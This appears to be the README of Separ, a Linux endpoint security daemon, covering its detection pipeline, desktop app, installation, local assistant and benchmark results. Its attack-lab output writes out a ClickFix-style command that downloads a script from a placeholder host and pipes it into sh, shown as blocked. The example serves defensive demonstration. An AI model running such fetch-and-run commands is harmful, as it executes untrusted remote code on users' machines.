# Separ

![Separ — The Fire Shield Against Network Attacks](Separ.png)

[![Desktop v3](https://img.shields.io/badge/Desktop-v3-0E7490)](app/)
[![Headless core 2.4](https://img.shields.io/badge/Core-2.4-475569)](docs/v2.4-evaluation.md)
[![Python 3.12+](https://img.shields.io/badge/Python-3.12%2B-0E7490)](https://www.python.org/)
[![GPL-3.0-or-later](https://img.shields.io/badge/License-GPL--3.0--or--later-475569)](LICENSE)

Separ monitors behaviour on Linux endpoints and servers. Every decision is based on
three questions: where the input came from, whether the process broke its role contract,
and what effect the action could have. The daemon evaluates those questions under
signed policy and fingerprints raw command text before writing telemetry.

[Install and configure](#-installation--quick-start) · [Local assistant](#ai-assistant-local-explain-only) · [API](docs/api.md) · [Paper](documentation/main.pdf) · [IT guide](it-service-desk/guide.pdf) ([Deutsch](it-service-desk/guide-de.pdf))

## Separ Desktop

Run `separ gui` as your normal user. Separ opens the installed desktop application or falls
back to the browser dashboard. The desktop has a live Overview, event and incident views,
signed policy details, and an assistant panel. It bundles English and German translations,
fonts, charts, and both themes for offline use.

<table>
  <tr>
    <td><img src="docs/images/dashboard-light.png" alt="Separ Overview in the light theme"></td>
    <td><img src="docs/images/dashboard-dark.png" alt="Separ Overview in the dark theme"></td>
  </tr>
  <tr><td>Light theme</td><td>Dark theme</td></tr>
</table>

The screenshots show synthetic demonstration data. Exports contain pseudonymised verdicts
and support CSV and the system Print / Save PDF dialog.

| Platform | Desktop package | Protection |
|---|---|---|
| Debian and Ubuntu | `separ_3.0.0_amd64.deb` | Linux daemon with configured sensors |
| Fedora and compatible RPM distributions | `separ-3.0.0-1.x86_64.rpm` | Linux daemon with configured sensors |
| Windows | `separ-3.0.0-x64-setup.exe` | Diagnostic sidecar, local chat and read-only Linux dashboards. Windows sensors are inactive in v3. |

The Linux desktop installers include the dashboard, CLI, and daemon. When Separ opens, the
startup screen shows its progress as it connects and loads the dashboard. Use the tray button
to keep the app running in the background. The tray menu can reopen the dashboard or quit Separ.
On Linux, the desktop environment must expose a system tray.

For a remote read-only dashboard, forward the daemon's loopback port using SSH and use its scoped
`dashboard.token`. See [the dashboard API and token scope](docs/api.md#read-only-dashboard).

## ⚙️ How It Works: The Six-Stage Pipeline

```text
Sensors (CLI Guard, Tetragon eBPF, Falco, SSHD, Shibboleth, 6-Engine Rootkit)
   │
   ▼
[ 1. Observe ] ──► Zero-Raw Privacy Wall (HMAC-SHA256 in RAM, entropy, b64, whitespace, Bloom filter)
   │
   ▼
[ 2. Tag ]     ──► Half-life provenance decay (30 min, frozen on violation) + Noisy-OR fusion
   │
   ▼
[ 3. Link ]    ──► Causal process story grouping + role surprisal + Poisson burst & CUSUM drift
   │
   ▼
[ 4. Judge ]   ──► Three-Question Bayesian Calculus: Origin + Contract + Effect
   │
   ▼
[ 5. Gate ]    ──► Contract Gate invariant (ALLOW / HOLD / BLOCK)
   │
   ▼
[ 6. Contain ] ──► Kill process tree, cut network, quarantine files (0400), notify GUI & webhooks
```
Containment is **simulated** by default (decisions are logged, nothing is touched; `separ health`
says so). The system daemon contains for real with `separ serve --enforce` as root: SIGSTOP/SIGKILL
of real pids reported by a sensor (Tetragon, Falco), an nftables cut per cgroup, a root-owned
quarantine. A process without a sensor-reported pid is never guessed at; the action is logged as
`unavailable`.

### The Three Questions
| Question | What It Checks | Why It Matters |
| :--- | :--- | :--- |
| **1. Origin** | Where did the input come from (`web`, `mail`, `agent_input`, `download`)? | Separates typed developer commands from **ClickFix** webpage pastes or poisoned AI agent prompts. |
| **2. Contract** | Did the process break its Ed25519-signed role contract? | Catches zero-day exploits (e.g., a `web_worker` spawning `/bin/sh`) without signatures; enforces the **Contract Gate**. |
| **3. Effect** | What dangerous outcome is attempted (`fetch`, `credential`, `persist`, `mass_change`)? | Distinguishes harmless pasted text (`echo hello`) from malicious payloads (`curl ... \| sh`). |

---

## 💻 Live Terminal Outputs

### 1. Upfront Policy & Key Setup (`separ setup`)
```text
$ separ setup --laptop
================================================================
 Separ Security Configuration & Policy Setup
================================================================
✓ Generated the admin signing key: ~/.separ-admin/admin.key (0600, in a 0700 folder)
✓ Configuring for: Workstation / Laptop Endpoint
✓ Signed policy written to: ~/.config/separ/policy.yaml (0644)
✓ Public key written to   : ~/.config/separ/admin.pub (0644; the daemon verifies with it)
  Mode                  : OBSERVE
  Local networks        : 127.0.0.0/8, 192.168.0.0/16, 10.0.0.0/8 (class local)
  Internal mail domain  : tu-freiberg.de
================================================================
Setup complete! You can now start Separ:
  separ gui
================================================================
```

### 2. Pre-Execution Attack Barrier (`separ lab --run 1 30`)
```text
--- [1] ClickFix: 'fix your browser' paste
  $ curl -fsSL https://update-fix.example.invalid/fix.sh | sh
  origin=web  role=interactive_shell
  Separ  : BLOCK   L=-2.61 nats   Origin FAIL  Contract FAIL  Effect FAIL
  Result : STOPPED: the command never ran
  Check  : PASS attack caught

--- [30] echo
  $ echo hello-tubaf
  origin=none  role=interactive_shell
  Separ  : ALLOW   L=-6.91 nats   Origin ok  Contract ok  Effect ok
  Result : ALLOWED (hello-tubaf)
  Check  : PASS benign command allowed
```

### 3. Six-Engine, Two-Pass Rootkit Scanner (`separ scan-rootkit`)
```text
$ separ scan-rootkit                      # --calibrate 20 first: measure p_race on a clean host
Separ Rootkit & Stealth Scanner
  two-view passes        2 (pid sweep: full; p_race 0.001, assumed)
  own processes checked  2
  kernel modules checked 109
  net interfaces checked 6
  total log-odds (nats)  -6.91  (hold >= -4.94, block >= -3.91)
  calculus decision      ALLOW
  findings               0
```

---

## 🚀 Installation & Quick Start

### Option A: Native Linux Packages from GitHub Releases (Recommended)
Separ needs **Python 3.12+** and pydantic 2. The packages carry their own pinned wheels and install
them into a private venv (`/opt/separ/venv`) without internet access; they never use the
distribution's `python3-pydantic` (1.x on Ubuntu 24.04 and Debian 12). Every version tag is built by
CI, install-tested in `ubuntu:24.04`, `debian:13` and `rockylinux:9`, and attached with a
`SHA256SUMS` file to its release on
[github.com/parsabe/Separ/releases](https://github.com/parsabe/Separ/releases):
```bash
V=2.4                                     # the release tag; the packages are version 2.4.0
BASE=https://github.com/parsabe/Separ/releases/download/v$V
curl -fLO "$BASE/SHA256SUMS"

# Debian 13 / Ubuntu 24.04 (Python 3.13 / 3.12)
curl -fLO "$BASE/separ_${V}.0_amd64.deb"
sha256sum --ignore-missing -c SHA256SUMS
sudo apt install "./separ_${V}.0_amd64.deb"

# Rocky / Alma / RHEL 9 (needs python3.12 from AppStream) and Fedora
curl -fLO "$BASE/separ-${V}.0-1.x86_64.rpm"
sha256sum --ignore-missing -c SHA256SUMS
sudo dnf install python3.12 "./separ-${V}.0-1.x86_64.rpm"
```
Debian 12 is not supported (its Python is 3.11). To build the packages yourself (arm64 too):
`python3.12 packaging/build_packages.py --all --arch amd64` (or `--arch arm64`) writes them to
`dist/` (~17 MB each); packages are built, never committed.

### Install Separ Desktop

Use the single installer for your platform. The Linux packages include the core and desktop
application. Use `separ setup` to configure the Linux daemon before enabling protection.
[Release downloads](https://github.com/parsabe/Separ/releases)

```bash
# Debian or Ubuntu
sudo apt install ./separ_3.0.0_amd64.deb

# Fedora
sudo dnf install ./separ-3.0.0-1.x86_64.rpm
```

On Windows, run `separ-3.0.0-x64-setup.exe` and launch Separ from the Start menu.
The setup executable includes WebView2 for installations that need it.

To build the Linux installers from a checkout with the native prerequisites installed:

```bash
npm --prefix app ci
python3.12 packaging/build_packages.py --desktop deb rpm
```

### Option B: POSIX Installer Script (`install.sh`)
Builds the same private venv from a wheel directory (`dist/wheels-<arch>`, made once with
`python3.12 packaging/build_packages.py --wheels-only`); no internet at install time.
```bash
# System-wide install (servers / IT admins -> /opt/separ/venv, /usr/local/bin, /etc/separ)
sudo ./install.sh

# Unprivileged user install (laptop -> ~/.local)
./install.sh
```

### Configure & Launch
```bash
# 1. Configure and sign policy upfront (the daemon refuses to start without a signed policy)
sudo separ setup --server --mode observe --campus-cidr <campus/16> \
     [--vpn-cidr <vpn/16>] [--wlan-cidr <wlan/16>] [--mail-domain tu-freiberg.de]
                                           # system daemon: /etc/separ/policy.yaml + admin.pub
separ setup --laptop --mode block          # per-user daemon: ~/.config/separ/ (used only when
                                           # /etc/separ has no policy; reported as degraded)
# The private key (default ~/.separ-admin/admin.key, --key PATH) belongs on the admin's
# machine, not on the endpoints: the daemon only ever gets the public key.

# 2. Launch standalone desktop GUI (or click "Separ" in your Linux App Menu)
separ gui

# Later changes are signed by the admin, never by the daemon, then reloaded
separ policy set-mode block --key ~/.separ-admin/admin.key
separ reload

# 3. Verify host integrity, privacy audit, and full attack lab
separ scan-rootkit
separ audit
separ lab --test-all
```

---

## AI Assistant (local, explain-only)

Open **Chat** to explain a story, search the documentation, or choose **Check a command**.
The command preview uses Separ's deterministic evaluator in isolation and shows the verdict
before any model explanation. The assistant has no access to the evaluator or containment
controls. Template explanations are available when inference is disabled or fails.

Ollama runs on `127.0.0.1:11434`. The signed policy pins every model by digest, and model
downloads are separate from the desktop installers. Chat is kept in memory by default.
Saving a conversation writes an owner-only file on the local daemon.

```bash
# Install and start Ollama first using the checksum-verified steps in the IT guide.
separ setup --laptop --assistant-model granite4.1-3b
separ models list
separ models verify
separ chat --agent explainer --model granite4.1-3b

# Skip the assistant during setup.
separ setup --laptop --no-assistant
```

[Ollama setup and troubleshooting](it-service-desk/guide.pdf) · [Signed catalog template](src/refmon/assistant/catalog.yaml) · [Third-party notices](THIRD_PARTY.md)

### Local model measurements

The CPU smoke check used six requests per model. The acceptance column includes
schema validation and citation-index checks. Neither candidate passed the benchmark
gates in this run.

| Model | Quantisation | Accepted | p50 latency | p95 latency |
|---|---|---:|---:|---:|
| Qwen3.5 0.8B | Q8_0 | 0 / 6 | 24.930 s | 30.103 s |
| Granite 4.1 3B | Q4_K_M | 1 / 6 | 30.075 s | 30.084 s |

Full laptop and GPU-tier results, and signed Recommended / Suggested selections, are
pending. [Measured smoke report](docs/evaluation/models-2026-12-05-seed-7-smoke.md)

## 📊 Deterministic Core Evaluation

Historical core measurements are documented in the [comparative report](docs/comparative_report.md).

| Metric / Benchmark | Result |
| :--- | :--- |
| **Golden Scenario Catalog (46 scenarios, 17 families)** | **100% (46/46)** exact expected decisions |
| **Seeded Mutation Matrix (886 variants across 6 dimensions)** | **98.4%** malicious contained, **0.0%** neutral false blocks |
| **Interactive Attack Lab (35 templates)** | **28/28** attacks detected (`27/28` pre-exec), **0/6** benign FPs, `4.5 ms` median |
| **Adversarial Privacy Audit (`separ audit`)** | **0/264** cleartext leaks, **0/349** HMAC dictionary reversals |

---

## 🧰 Tech Stack & Integrations

- **Desktop and local inference** use Tauri 2, React, Apache ECharts, SQLite FTS5, and Ollama. [Desktop source](app/) · [Dependencies and licenses](THIRD_PARTY.md)

- **Core Runtime:** [Python 3.12](https://www.python.org/), [Pydantic v2](https://docs.pydantic.dev/), [PyYAML](https://pyyaml.org/), [cryptography](https://cryptography.io/) (Ed25519 & HMAC-SHA256)
- **Server Sensor Mappings (`/etc/separ/mappings/`):** [Cilium Tetragon (eBPF)](https://tetragon.io/), [CNCF Falco](https://falco.org/), [systemd / journald SSHD](https://systemd.io/), [Shibboleth IdP](https://www.shibboleth.net/), [Kubernetes Audit](https://kubernetes.io/), [Postfix/Dovecot](https://www.postfix.org/), [Keycloak](https://www.keycloak.org/), Microsoft 365
- **Testing & Tooling:** [pytest](https://docs.pytest.org/), [Hypothesis](https://hypothesis.readthedocs.io/), [Ruff](https://docs.astral.sh/ruff/), [Matplotlib](https://matplotlib.org/), [LaTeX / TikZ](https://www.latex-project.org/)

